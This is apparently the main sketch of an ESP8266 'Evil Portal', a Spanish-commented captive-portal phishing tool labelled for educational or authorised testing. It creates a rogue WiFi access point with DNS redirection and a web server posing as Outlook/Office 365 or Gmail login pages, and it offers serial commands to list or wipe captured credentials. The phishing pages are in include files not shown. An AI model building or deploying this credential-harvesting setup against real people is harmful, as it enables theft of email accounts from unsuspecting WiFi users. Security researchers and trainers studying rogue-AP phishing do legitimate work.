/*
 * Evil Portal - ESP8266
 * Portal cautivo para pruebas de seguridad
 * SOLO USO EDUCATIVO/AUTORIZADO
 */

// =================== CONFIGURACIÓN ===================
#include "config.h"
#include "wifi_manager.h"
#include "web_server.h"
#include "dns_server.h"
#include "credentials.h"

// =================== LIBRERÍAS ===================
#include <ESP8266WiFi.h>
#include <DNSServer.h>
#include <ESPAsyncWebServer.h>

// =================== VARIABLES GLOBALES ===================
DNSServer dnsServer;
AsyncWebServer server(80);

// =================== SETUP ===================
void setup() {
  Serial.begin(115200);
  delay(1000);
  
  Serial.println("\n\n========================================");
  Serial.println("       EVIL PORTAL - ESP8266");
  Serial.println("========================================");
  
  // Mostrar configuración
  Serial.print("Portal Type: ");
  switch(CURRENT_PORTAL) {
    case OUTLOOK: Serial.println("Outlook/Office 365"); break;
    case GMAIL: Serial.println("Gmail"); break;
    default: Serial.println("Generic"); break;
  }
  
  Serial.println("SSID: " + String(AP_SSID));
  Serial.println("Admin Password: " + String(ADMIN_PASSWORD));
  
  // Inicializar WiFi en modo AP
  WiFiManager::setupAP();
  
  // Inicializar servidor DNS
  DNSServerManager::setup(&dnsServer);
  
  // Configurar rutas del servidor web
  WebServerManager::setup(&server);
  
  Serial.println("\nPortal listo!");
  Serial.println("IP: " + WiFi.softAPIP().toString());
  Serial.println("Admin Panel: http://192.168.4.1/admin");
  Serial.println("========================================");
  
  Serial.println("\nComandos disponibles:");
  Serial.println("1 - Ver credenciales capturadas");
  Serial.println("2 - Borrar todas las credenciales");
  Serial.println("3 - Ver clientes conectados");
  Serial.println("4 - Reiniciar portal");
  Serial.println("5 - Mostrar información del sistema");
  Serial.println("\n");
}

// =================== LOOP ===================
void loop() {
  // Procesar peticiones DNS
  dnsServer.processNextRequest();
  
  // Comandos por Serial
  if (Serial.available() > 0) {
    char command = Serial.read();
    handleSerialCommand(command);
  }
  
  delay(10);
}

// =================== MANEJADOR DE COMANDOS ===================
void handleSerialCommand(char cmd) {
  switch(cmd) {
    case '1':
      CredentialManager::listAll();
      break;
      
    case '2':
      CredentialManager::clearAll();
      Serial.println("[INFO] Credenciales borradas");
      break;
      
    case '3':
      Serial.print("[INFO] Clientes conectados: ");
      Serial.println(WiFi.softAPgetStationNum());
      break;
      
    case '4':
      Serial.println("[INFO] Reiniciando...");
      ESP.restart();
      break;
      
    case '5':
      Serial.println("\n=== INFORMACIÓN DEL SISTEMA ===");
      Serial.println("Portal: " + String(CURRENT_PORTAL == OUTLOOK ? "Outlook" : 
                                        CURRENT_PORTAL == GMAIL ? "Gmail" : "Generic"));
      Serial.println("SSID: " + String(AP_SSID));
      Serial.println("IP: " + WiFi.softAPIP().toString());
      Serial.println("Capturas: " + String(CredentialManager::getCount()));
      Serial.println("Clientes: " + String(WiFi.softAPgetStationNum()));
      Serial.println("Uptime: " + String(millis() / 1000) + "s");
      Serial.println("Memoria libre: " + String(ESP.getFreeHeap()) + " bytes");
      Serial.println("=============================\n");
      break;
      
    default:
      if(cmd != '\n' && cmd != '\r') {
        Serial.println("[ERROR] Comando no reconocido");
      }
      break;
  }
}